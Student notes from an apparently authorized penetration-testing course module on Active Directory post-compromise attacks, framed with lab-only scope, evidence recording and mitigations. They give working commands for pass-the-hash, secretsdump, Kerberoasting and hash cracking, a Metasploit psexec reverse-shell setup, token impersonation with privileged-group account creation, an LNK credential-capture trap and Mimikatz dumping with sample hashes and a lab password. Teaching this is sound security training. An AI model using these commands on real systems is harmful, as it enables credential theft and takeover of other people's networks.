---
id: M08-STUDENT-NOTES
title: M08 Student Notes
type: student-notes
status: validated
version: "1.0.0"
owner: TCOD
audience: [student]
export: include
last_reviewed: 2026-08-31
tags: [active-directory, post-compromise, credential-access, kerberoasting, token-impersonation]
module: M08
reviewers:
  - technical-reviewer
  - instructional-reviewer
approved_by: TCOD
release_date: 2026-08-31
---

# M08 — AD Post-Compromise Attacks

## What This Module Is For

M06 gave you an approved way into the LAB-03 Active Directory environment. M07 helped you understand what the current identity and host context can see. M08 asks: **what can this access safely prove next?**

You will use approved credential material, tools, targets, and instructor direction to validate selected post-compromise attack techniques. You will also record what each result means, what it does not mean, and what should be handed to M09.

> [!danger] Authorized lab only
> Run these workflows only inside your assigned isolated LAB-03 environment, against the targets and accounts authorized by the instructor. Stop immediately if a host, address, account, file, or output appears outside the assigned course lab.

## Starting Point

The normal M08 starting point is:

```text
M06 credential or foothold result
+ M07 host/domain/enumeration evidence
+ instructor-confirmed LAB-03 scope
```

Create your M08 evidence folders:

```bash
mkdir -p ~/labs/play-ground/m08/{pass-attacks,hashes,kerberoast,tokens,lnk,mimikatz,screenshots,notes}
```

Do not record unnecessary plaintext passwords, hashes, tickets, token output, or broad credential-dumping output. Capture the minimum evidence that proves the result and supports your interpretation.

## The M08 Decision Model

> [!abstract] Post-compromise attack model
> 1. Confirm the current identity and approved target.
> 2. Identify the material you have: password, hash, ticket-like material, token/session, file-trigger condition, or dump output.
> 3. Select the least complex approved method that answers the question.
> 4. Validate identity, host, privilege, and effect.
> 5. Preserve evidence and stop at the module boundary.

A result is not valid just because a tool prints something interesting. You need to know which account was used, which host was tested, whether the access was local or domain context, whether the result proves authentication, authorization, or impact, what evidence supports it, and what belongs to M09 rather than M08.

## M08 Is Not M09

M08 can reach or observe high-impact credential material in the lab. That does not turn M08 into the domain-compromise module. M09 owns what to do after confirmed high-privilege domain compromise.

> [!warning] Boundary rule
> When you prove the credential, hash, ticket, token, or tool result, stop and document. Do not expand into persistence, broad lateral movement, domain-wide changes, or post-exploitation unless the instructor explicitly directs a bounded proof.

## 1. Pass Attacks

Pass attacks reuse valid authentication material. They are not magic privilege escalation. They let you authenticate as an identity; what you can do after that depends on that identity’s permissions.

### Pass the password

If you have a valid username and cracked or provided password, you can test where that credential works in the approved LAB-03 range.

```bash
nxc smb <subnet-cidr> -u <username> -p <password>
```

Record account used, target or subnet, authentication success or failure, whether `Pwn3d!` appears, what that indicator means, and evidence path.

> [!info] What `Pwn3d!` means
> In NXC SMB output, `Pwn3d!` indicates that the tool observed administrative-level access in that host/protocol context. It does not automatically mean domain compromise, persistence, or unrestricted lateral movement.

### Pass the hash

Pass-the-hash is possible because, in NTLM authentication, the **NT hash is effectively password-equivalent credential material**. Windows does not always need the plaintext password to authenticate; it needs proof that the client can calculate the right cryptographic response.

A simplified NTLM flow is:

1. A user has a password.
2. Windows derives an NT hash from that password.
3. A server sends a challenge during NTLM authentication.
4. The client calculates a response using the NT hash as key material.
5. The server or domain controller verifies the response.

The critical point:

```text
NTLM does not require the plaintext password during authentication.
It requires the ability to compute the right response.
```

So if someone has the NT hash, they may be able to authenticate without cracking the original password. What they can do still depends on account privileges.

For lateral movement or remote administration, the compromised account usually needs local administrator rights on the target host, access to a network service, useful domain privileges, or reused local administrator credentials.

Instructor-directed Impacket step:

```text
impacket-secretsdump '<domain>/<username>:<password>@<target-ip>'
```

NXC pass-the-hash step:

```text
nxc smb <target-ip> -u <username> -H <hash> -d <domain>
```

NXC local-auth example:

```text
nxc smb <target-ip> -u <local-username> -H <hash> --local-auth
```

> [!tip] Password, hash, and local auth are different decisions
> A plaintext password, a domain NT hash, and a reused local administrator hash can produce different results on the same host. Always record the identity format and whether the test used domain or local authentication.

### Pass attack evidence

| Field | What to record |
|---|---|
| Material | Password, hash, or fallback material category |
| Account context | Domain or local identity |
| Target | Host, subnet, or service |
| Result | Authentication, administrative access, failure, or partial success |
| Evidence | File path, screenshot, or copied terminal snippet |
| Interpretation | What this proves and what it does not prove |
| Boundary | What activity stops here or moves to M09 |

### NXC database awareness:
`nxcdb` is NetExec’s interactive database shell. NetExec automatically stores discovered/used credentials and other protocol-specific information in SQLite databases under `~/.nxc/workspaces/`. Each workspace has separate databases such as `smb.db`, `ldap.db`, etc

```
nxcdb
```

You’ll get something like:

```
nxcdb (default) >
```

The most useful first commands are:

```
help
workspace list
proto smb
help
hosts
creds
shares
```

For example, a typical session to see what NetExec has stored:

```
$ nxcdb

nxcdb (default) > workspace list

nxcdb (default) > proto smb
nxcdb (default)(smb) > help

nxcdb (default)(smb) > hosts
nxcdb (default)(smb) > creds
nxcdb (default)(smb) > shares
```

`hosts` shows systems stored in the selected protocol database, while `creds` shows stored credentials/hashes and `shares` shows discovered SMB shares. Depending on the current NetExec version/protocol, you may also see commands such as:

```
groups
dpapi
wcc
export
clear_database
```

Use:

```
help hosts
help creds
help shares
help export
```

to see the exact syntax supported by your installed version. The current official documentation specifically recommends using `help <topic>` because commands differ between protocol databases.

##### Workspaces

NetExec separates engagements using workspaces:

```
workspace list
workspace create lab
workspace lab
workspace default
```

For example:

```
nxcdb (default) > workspace create test
nxcdb (test) > workspace default
nxcdb (default) >
```

The files themselves are stored in:

```
~/.nxc/workspaces/
```

So you can also inspect them from Linux:

```
find ~/.nxc/workspaces -maxdepth 2 -type f
```

You may see something similar to:

```
~/.nxc/workspaces/default/smb.db
~/.nxc/workspaces/default/ldap.db
~/.nxc/workspaces/default/winrm.db
```

NetExec loads the database corresponding to the selected protocol from the active workspace.


## 2. Windows Credential Storage and Process Context

You will hear three Windows terms repeatedly: **SAM**, **LSA**, and **LSASS**.

```text
SAM   = local account store
LSA   = security decision engine and policy authority
LSASS = Windows process where LSA runs and active logon-session state may exist
```

### SAM

SAM is primarily about local accounts: local Administrator, local Guest, local users created on a workstation or server, and local groups such as local Administrators or Remote Desktop Users. SAM-derived material usually matters for **local account compromise**, especially when local administrator passwords are reused across endpoints.

### LSA

LSA is the Local Security Authority. It is a Windows security component involved in local security policy, logon rights, token creation, authentication package coordination, and security decisions. When people mention **LSA secrets**, they usually mean sensitive secrets protected in the LSA/SECURITY area, such as service-account material, cached domain-related secrets, or machine/account secrets depending on context.

### LSASS

LSASS is the process:

```text
C:\Windows\System32\lsass.exe
```

LSASS hosts LSA functionality and maintains active logon-session security state. It may contain sensitive material for users who have logged on and whose sessions remain active.

> [!danger] Credential material is sensitive
> A SAM hash, LSA secret, or LSASS observation can represent reusable authentication material. Capture only what the instructor requires and keep it inside the approved evidence workflow.

## 3. Dumping and Cracking Hashes

Credential dumping is sensitive because it can expose reusable secrets. In M08, you only use approved LAB-03 targets, approved tools, and instructor-directed workflows.

Impacket examples:

```text
impacket-secretsdump '<domain>/<username>:<password>@<target-ip>'
```

```text
impacket-secretsdump '<local-username>@<target-ip>' -hashes <hash>
```

NXC examples:

```text
nxc smb <taget-ip> -u <username> -p <password> --sam

nxc smb <taget-ip> -u <username> -p <password> --lsa

nxc smb <taget-ip> -u <username> -p <password> -M lsassy
```

The current course lab flow can be summarized as:

```text
LLMNR result → cracked w.white material → credential use → new login
→ secrets dump → local admin hashes → controlled network retest with local accounts
```

### Hash cracking

When you are given a hash format that includes `LM:NT`, the NT portion is the part used for the directed NT hash cracking step.

```bash
echo '<NT HASH PART>' > ntlm.txt
```

Then follow the approved cracking workflow:

```text
hashcat -m 1000 ntlm.hash /usr/share/wordlists/rockyou.txt
```

> [!warning] Cracking is not guaranteed
> A cracking attempt can fail for valid reasons: strong password, wrong hash type, wrong input, wrong mode, wrong wordlist, or tool/resource issue. A well-documented controlled failure is still evidence.

## 4. Pass Attack Mitigations

Mitigations make pass attacks harder and reduce their blast radius: avoid reusing local administrator passwords, disable or restrict Guest and built-in Administrator where appropriate, limit local administrators, use long unique passwords, use privileged access management for sensitive accounts, and avoid unnecessary privileged interactive logons.

## 5. Kerberoasting

Kerberoasting targets service accounts with Service Principal Names.

An **SPN** is the Kerberos name that maps a service instance to the AD account running that service. When an SPN is assigned to a regular domain service account, an authenticated domain user can request a Kerberos service ticket for that SPN. That ticket is encrypted with key material derived from the service account password. If the service account uses a weak or human-created password, the ticket material may be cracked offline.

> [!note] Lab impact lesson
> LAB-03 intentionally demonstrates why service accounts should not be highly privileged. A Kerberoast result that exposes privileged service-account material is an M08 impact lesson; broader domain compromise remains M09.

Enumeration:
```
impacket-GetUserSPNs <domain>/<username>:<password> -dc-ip <dc-ip>
```

This authenticates to the domain controller and **enumerates accounts that have Service Principal Names (SPNs)**. In practice, it tells you which domain accounts are candidates for Kerberoasting, along with SPN-related information.

Execution:

```bash
impacket-GetUserSPNs <domain>/<username>:<password> -dc-ip <dc-ip> -request
```

On environments where **RC4 is disabled**, this one-line workflow may fail with older Impacket versions because they may attempt to use RC4 during Kerberos authentication or ticket negotiation.

Modern Active Directory configurations increasingly prefer or require **AES128/AES256**. Newer Impacket versions include options to avoid RC4, but if the installed Kali package does not support that behavior, obtain a Kerberos TGT first and then reuse the resulting credential cache:
```bash
impacket-getTGT '<domain>/<username>:<password>' -dc-ip <dc-ip>

export KRB5CCNAME=<username>.ccache

impacket-GetUserSPNs <domain>/<username> -k -no-pass  -dc-ip <dc-ip> -request
```
Here, `getTGT` obtains a TGT using an encryption type accepted by the KDC. `GetUserSPNs` then uses that cached Kerberos credential instead of performing password-based authentication again.

The **TGT encryption type and the requested service-ticket encryption type are separate**. Even if the TGT uses AES, the returned TGS may use AES or RC4 depending on the KDC policy and the target service account's supported encryption types.

Save obtained hash into a file and crack:
```text
# RC4
hashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt -O

# AES256
hashcat -m 19700 hash.txt /usr/share/wordlists/rockyou.txt
```

>[!note] Common TGS hash prefixes
>$krb5tgs$23$...  = RC4
$krb5tgs$17$...  = AES128
$krb5tgs$18$...  = AES256

Record the account and SPN observed, ticket/hash artifact path, cracking result or fallback result, privilege impact, mitigation note, and stop boundary before M09.

### Kerberoasting mitigations

At M08 depth, remember that long random service-account passwords reduce crackability, service accounts should use least privilege, service accounts should not be Domain Admins, and modern managed service-account patterns can reduce risk in properly managed AD environments.

## 6. Token Impersonation

Tokens are temporary security objects associated with logon/session context. They help Windows decide what a user or process can access without asking for the password every time.

At M08 depth, remember that delegate-style context is associated with interactive logon or remote desktop-style access, and impersonate-style context can appear in non-interactive situations such as network access or service behavior. A token is not a password. Token impersonation depends on host access, privileges, and whether the target user’s session/token is actually present.

> [!warning] Tokens are session-dependent
> If the user signed out, the token may not be available. If the user switched session or remains logged in, the token may be visible depending on the host and tool context.

The course uses Metasploit with Incognito for this controlled lab demonstration and student-follow activity.

```text
msfconsole

msf > use exploit/windows/smb/psexec

msf exploit(windows/smb/psexec) > set payload windows/x64/meterpreter/reverse_tcp

msf exploit(windows/smb/psexec) > set rhosts <target-ip>

msf exploit(windows/smb/psexec) > set smbuser <username>

msf exploit(windows/smb/psexec) > set smbpass <password>

msf exploit(windows/smb/psexec) > set smbdomain <domain>

msf exploit(windows/smb/psexec) > set lhost <attacker-ip>

msf exploit(windows/smb/psexec) > run

meterpreter > shell

C:\Windows\system32>whoami

C:\Windows\system32>^C
Terminate channel 1? [y/N]  y

meterpreter > load incognito
```

```text
meterpreter > help


Incognito Commands
==================

    Command                   Description
    -------                   -----------
    add_group_user            Attempt to add a user to a global group with all tokens
    add_localgroup_user       Attempt to add a user to a local group with all tokens
    add_user                  Attempt to add a user with all tokens
    impersonate_token         Impersonate specified token
    list_tokens               List tokens available under current user context
    snarf_hashes              Snarf challenge/response hashes for every token
```

```text
meterpreter > list_tokens -u
```

```text
meterpreter > shell
# add new user
C:\Windows\system32>net user /add ehrmantraut Password1@ /domain
# add to local backup operators
C:\Windows\system32>net localgroup "backup operators" ehrmantraut /add
# enable winRM connection
C:\Windows\system32>net localgroup "remote management users" ehrmantraut /add
# check membership in groups
C:\Windows\system32>net user ehrmantraut /domain
```

Bounded proof step. The approved proof is to create or validate `ehrmantraut` and place that account in Backup Operators, not Domain Admins. This creates a tracked M09 handoff state for backup-mediated `NTDS.dit` exposure.

#### `net group` vs. `net localgroup`

Use **`net localgroup`** to manage membership in local or built-in groups, such as `Backup Operators`:

```
net localgroup "Backup Operators" <USERNAME> /add
```

Use **`net group`** with the `/domain` option to manage membership in Active Directory domain groups, such as `Domain Admins`:

```
net group "Domain Admins" <USERNAME> /add /domain
```

**Rule of thumb:** `net localgroup` manages local/built-in groups, while `net group ... /domain` manages domain groups.

After this segment, confirm that the proof user, Backup Operators and Remote Management Users membership are recorded as the intended M09 handoff state. If M09 will not follow in the same lab run, remove the membership/account or restore the snapshot as directed. Record the handoff or reset decision.

> [!danger] High-impact proof
> Adding a user to a privileged group is high-impact even in a lab. Do it only when the instructor directs it, only in LAB-03, and only as a bounded proof. Record the action, the Backup Operators membership, and whether the state is preserved for M09 or cleaned up/reset.

## 7. LNK File Attacks

An LNK file attack places a shortcut-like file where a controlled user interaction can trigger authentication behavior. In M08, this is a lab-controlled trigger. It is not social engineering against real users.

```text
Place approved LNK artifact → controlled trigger occurs → listener observes authentication event
```

> [!info] Something must trigger the file
> LNK attacks are not magic. The file must be placed where the test user can reach it, the listener must be ready, and the controlled trigger must occur.

Generate the LNK file on windows host using PowerShell (use `capncook` machine and `j.pinkman:Password2`):

```powershell
$objShell = New-Object -ComObject WScript.shell 
$lnk = $objShell.CreateShortcut("C:\test.lnk") 
$lnk.TargetPath = "\\10.10.10.1\@test.png" 
$lnk.WindowStyle = 1 
$lnk.IconLocation = "%windir%\system32\shell32.dll, 3" 
$lnk.Description = "Test" 

$lnk.HotKey = "Ctrl+Alt+T" 
$lnk.Save()
```

>[!info] Script location
>Script code is saved on `capncook` `j.pinkman` desktop - LNK_FILE.txt

Transfer it to the designated location:

```text
Open Explorer and move link file to `\\hermanos-dc\BlueSky` and close explorer.
```

Run the listener:

```text
sudo responder -I <interface> -dP
```

Record location, listener start time, controlled trigger time, captured output or controlled absence, and cleanup status.

### LNK using NXC

NXC can automate a similar workflow through Slinky when conditions support it. Your instructor may demonstrate this if time allows.

```text
nxc smb <target-ip> -d <domain> -u <username> -p <password> -M slinky -o NAME=<file-name> server=<attacker-ip>
```

- slinky is build in module, it will look for shared file accessible for our user, if there is it will upload the link file for us
## 8. GPP `cPassword` Attacks

GPP `cPassword` is awareness-only in M08.

Group Policy Preferences historically allowed administrators to configure policies with embedded credentials. Those credentials were stored in XML as `cPassword`. The encryption key became publicly known, and Microsoft later addressed the issue. Old files can still remain in SYSVOL if environments were not cleaned up.

What you need to know: it is old but still relevant to recognize, old SYSVOL XML artifacts can persist, a finding should distinguish discovery from abuse, live decryption is not part of M08, and mitigation is patching plus removing old GPP XML artifacts that contain credential material.

## 9. Credential Dumping with Mimikatz

Mimikatz is a module-based Windows credential and identity-abuse toolkit. It can interact with credential material, Kerberos tickets, Windows secrets, certificates, and tokens depending on module and privilege.

M08 uses it only to show why credential material on Windows hosts is sensitive and why tool execution is heavily controlled.

> [!danger] No evasion or bypass
> The lab is intentionally weakened so the demonstration works. Normal endpoint protection may detect Mimikatz-like behavior. This course does not teach obfuscation, evasion, bypass, stealth, or payload mutation.

Instructor-directed workflow:

Navigate to `mimikatz` location and run python http server:

```bash
python3 -m http.server 80 
```

Open `virtualbox` and login to `capncook` using `w.white:Password1`. Open `edge` and navigate to `10.10.10.1` and download `mimikatz` - select to `keep` when downloading.cd c:us

Start `cmd` as `administrator` and navigate to `mimikatz` location then execute:
```cmd
.\mimikatz.exe

privilege::debug
sekurlsa::logonPasswords
```

Expected output:
```cmd
<SNIP>
Authentication Id : 0 ; 5556679 (00000000:0054c9c7)
Session           : CachedInteractive from 2
User Name         : Administrator
Domain            : LOSPOLLOS
Logon Server      : HERMANOS-DC
Logon Time        : 8/31/2026 2:44:56 AM
SID               : S-1-5-21-2146669661-3929778639-2536249391-500

msv :
  [00000003] Primary
  * Username : Administrator
  * Domain   : LOSPOLLOS
  * NTLM     : 920ae267e048417fcfe00f49ecbd4b33
  * SHA1     : 980b0585a46a18e462561c0dd564fa1fef27f2bf
  * DPAPI    : af278b024ba52d1694b1148831610749

tspkg :

wdigest :
  * Username : Administrator
  * Domain   : LOSPOLLOS
  * Password : (null)

kerberos :
  * Username : Administrator
  * Domain   : LOSPOLLOS.LOCAL
  * Password : P@$$w0rd!

ssp : KO
credman :
<SNIP>
```

The plaintext credential shown under Credential Manager is present because a network file share has been mounted and configured to reconnect automatically. To support this persistent connection, Windows has stored the associated credentials, allowing the password to be recovered in plaintext from the credential store.

Record host, current user context, tool category, observed credential-material category, whether the result relates to a saved credential, live session, or other lab condition, no-evasion statement, and evidence path.

## 10. Post-Compromise Attack Strategy

When you have an account, hash, ticket, token, or dump result, ask what the lowest-risk useful next step is.

Quick wins include Kerberoasting, approved secretsdump workflow, pass-the-password, pass-the-hash, and saved-credential or mapped-drive observations. If there are no quick wins, return to enumeration, check where the account has access, review old vulnerabilities and misconfigurations, ask what the next module owns, and document the limitation.

> [!success] M08 readiness
> You are ready for M09 when you can explain what material you have, what it proved, what it did not prove, what evidence supports it, and what controlled question should be answered next.

## Evidence Worksheet

| Technique | Input context | Target | Result | Evidence path | Interpretation | Stop boundary |
|---|---|---|---|---|---|---|
| Pass the password |  |  |  |  |  |  |
| Pass the hash |  |  |  |  |  |  |
| SAM/LSA/LSASS |  |  |  |  |  |  |
| Hash cracking |  |  |  |  |  |  |
| Kerberoasting |  |  |  |  |  |  |
| Token impersonation |  |  |  |  |  |  |
| LNK file attack |  |  |  |  |  |  |
| GPP `cPassword` | awareness | none |  |  |  | reference only |
| Mimikatz |  |  |  |  |  |  |

## Common Errors

| Error | Correction |
|---|---|
| Treating a login success as admin access | Verify authorization and privilege separately. |
| Treating `Pwn3d!` as domain compromise | Interpret it as an administrative-access indicator for that host/protocol context. |
| Confusing local and domain accounts | Record the account format every time. |
| Cracking the wrong hash portion | Confirm the hash type and instructor-directed input. |
| Assuming Kerberoasting always succeeds | Cracking depends on service-account password strength and correct tool/input handling. |
| Expecting a token when the user signed out | Token availability depends on session state. |
| Running the listener after the LNK trigger | Listener must be ready first. |
| Pasting broad Mimikatz output into notes | Capture minimum sufficient evidence and follow instructor direction. |
| Trying bypass/evasion when a tool is blocked | Stop and notify the instructor. Bypass/evasion is excluded. |

## Self-Check

1. What is the difference between using a password and using an NT hash?
2. What does `Pwn3d!` prove in NXC output?
3. Why are SAM, LSA, and LSASS different evidence categories?
4. Why can Kerberoasting work with a normal authenticated domain user?
5. Why does token impersonation depend on logged-on session state?
6. What must happen before an LNK file attack produces a capture?
7. Why is GPP `cPassword` still worth recognizing if the issue is old?
8. Why is Mimikatz execution allowed only in a controlled lab workflow?
9. What belongs in the M09 handoff instead of being executed in M08?

## Final M09 Handoff

At the end of M08, prepare a short note:

```text
Current controlled credential/material context:
Validated technique outcomes:
Highest observed privilege or impact:
Evidence paths:
Mitigation observations:
Sensitive-output handling notes:
Unresolved uncertainty:
M09 Backup Operators handoff state for `ehrmantraut`:
Recommended M09 question:
Cleanup/reset status:
```
